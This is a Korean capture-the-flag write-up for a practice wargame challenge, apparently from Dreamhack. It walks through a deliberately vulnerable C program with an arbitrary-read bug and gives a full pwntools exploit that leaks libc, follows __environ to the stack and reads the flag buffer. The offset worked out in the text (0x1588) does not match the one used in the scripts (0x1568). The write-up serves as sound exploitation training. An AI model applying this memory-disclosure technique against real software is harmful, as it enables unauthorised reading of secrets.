### 🍞 개념

---

### `__environ`

libc 내부에 정의된 전역 변수

프로세스의 환경 변수 배열(`envp`)이 스택 상 어디에 위치하는지를 가리키는 포인터

```c
char **__environ;  // libc.so 안의 전역 변수
```

<img width="1116" height="608" alt="image" src="https://github.com/user-attachments/assets/359cee10-e193-43a4-b276-2a88fb0ff60a" />

### 🔎 코드 분석

---

```c
// Name: environ.c
// Compile: gcc -o environ environ.c

#include <fcntl.h>
#include <stdio.h>
#include <unistd.h>
#include <signal.h>
#include <stdlib.h>

void sig_handle() {
  exit(0);
}
void init() {
  setvbuf(stdin, 0, 2, 0);
  setvbuf(stdout, 0, 2, 0);

  signal(SIGALRM, sig_handle);
  alarm(5);
}

void read_file() {
  char file_buf[4096];

  int fd = open("./flag", O_RDONLY);
  read(fd, file_buf, sizeof(file_buf) - 1);
  close(fd);
}

int main() {
  char buf[1024];
  long addr;
  int idx;

  init();
  read_file();

  printf("stdout: %p\n", stdout);

  while (1) {
    printf("> ");
    scanf("%d", &idx);
    switch (idx) {
      case 1:
        printf("Addr: ");
        scanf("%ld", &addr);
        printf("%s", (char *)addr);
        break;
      default:
        break;
    }
  }
  return 0;
}

```

<img width="338" height="374" alt="image" src="https://github.com/user-attachments/assets/8326f65e-085a-4aad-a8bf-d70cd8615c36" />

보호기법 다 걸려있다

```c
void read_file() {
  char file_buf[4096];

  int fd = open("./flag", O_RDONLY);
  read(fd, file_buf, sizeof(file_buf) - 1);
  close(fd);
}
```

`read_file` 함수를 통해 `flag` 의 내용을 `file_buf`에 저장할 수 있음

메인에서 `read_file`이 호출되고 있기 때문에 스택 내 변수 `file_buf`에 `flag` 내용이 들어있을 것임

```c
case 1:
        printf("Addr: ");
        scanf("%ld", &addr);
        printf("%s", (char *)addr);
```

`while`문 내에서 파일 내용을 읽어올 수 있음

```c
  printf("stdout: %p\n", stdout);
```

프로그램 시작하자마자 `stdout`의 주소를 출력해주기 때문에 이를 이용할 수 있을 것 같다

### 🗡️ 익스플로잇

---

환경변수는 스택에 있고, 그 환경변수를 가리키는 `**__environ` 포인터는 `libc.so` 안에 전역변수로 위치한다

#### 1️⃣ stdout을 이용해 `__environ` 포인터를 구할 수 있다

#### 2️⃣ `__environ` 포인터를 통해 stack의 위치를 알 수 있다

#### 3️⃣ stack에서 `file_buf`를 알 수 있다

### 1️⃣ stdout으로 `__environ` 구하기

```python
elf = ELF('./libc.so.6')

p.recvuntil(b': ')
stdout = int(p.recvuntil(b'\n'), 16)
libc_base = stdout - elf.symbols['_IO_2_1_stdout_']
libc_environ = libc_base + elf.symbols['__environ']
```

### 2️⃣ `__environ` 통해 stack 위치 구하기

<img width="774" height="104" alt="image" src="https://github.com/user-attachments/assets/52b03fb7-4664-46fd-ab2f-dd9bcc12ee19" />

`__environ`은 포인터이기 때문에, `__environ`이 가리키는 값이 스택의 주소

`0x00007fffffffe238`

`read_file` 함수를 disass 해보면

<img width="920" height="342" alt="image" src="https://github.com/user-attachments/assets/d908257d-2876-4df5-82bc-05b58c50ac65" />

`rcx`에 `read_buf`를 저장하고 `rcx`를 다시 `rsi`에 옮긴다

`read`를 `call`하기 직전에 브레이크포인트를 걸어보자

<img width="522" height="170" alt="image" src="https://github.com/user-attachments/assets/6fd92543-ed29-45f4-be12-a0d17cab13ef" />

브레이크 포인트를 건 후 `rcx`와 `rsi`를 확인하면 `0x7fffffffccb0`이므로 버퍼가 이곳에 존재한다는 것을 알 수 있다

`0x7fffffffccb0` 과 `0x00007fffffffe238` 사이의 오프셋 차이를 구하면

<img width="750" height="124" alt="image" src="https://github.com/user-attachments/assets/15b29872-dff9-4920-b33c-d344b11f351d" />

`0x1588`임을 알 수 있음

`__environ`이 가리키는 스택의 위치에서 `0x1588`을 빼면 `file_buf`가 존재한다

```python
p.sendlineafter(b'> ', b'1')
p.sendlineafter(b'Addr: ', str(libc_environ).encode())

stack_environ = u64(p.recv(6).ljust(8, b'\x00'))

file_content = stack_environ - 0x1568
print(file_content)
```

알아낸 `file_buf`의 위치를 읽는 명령어를 실행하면

```python
p.sendlineafter(b'>', b'1')
p.sendlineafter(b'Addr: ', str(file_content).encode())
p.interactive()
```

```python
from pwn import *

p = remote('host3.dreamhack.games', 9130)

elf = ELF('./libc.so.6')

p.recvuntil(b': ')
stdout = int(p.recvuntil(b'\n'), 16)
libc_base = stdout - elf.symbols['_IO_2_1_stdout_']
libc_environ = libc_base + elf.symbols['__environ']

p.sendlineafter(b'> ', b'1')
p.sendlineafter(b'Addr: ', str(libc_environ).encode())

stack_environ = u64(p.recv(6).ljust(8, b'\x00'))

file_content = stack_environ - 0x1568
print(file_content)

p.sendlineafter(b'>', b'1')
p.sendlineafter(b'Addr: ', str(file_content).encode())
p.interactive()
```

<aside>
💡

#### 로컬과 원격의 스택 오프셋이 다를 때

```python
def read_at(addr):
    p.sendlineafter(b'> ', b'1')
    p.sendlineafter(b'Addr: ', str(addr).encode())
    return p.recv(6)   # 문제 포맷에 맞게 조정

# environ에서 아래로 스캔
for off in range(0x1000, 0x2000, 8):
    data = read_at(stack_environ - off)
    if b'DH{' in data:
        log.success(f"found at environ - {hex(off)}")
        break
```

엄..

</aside>
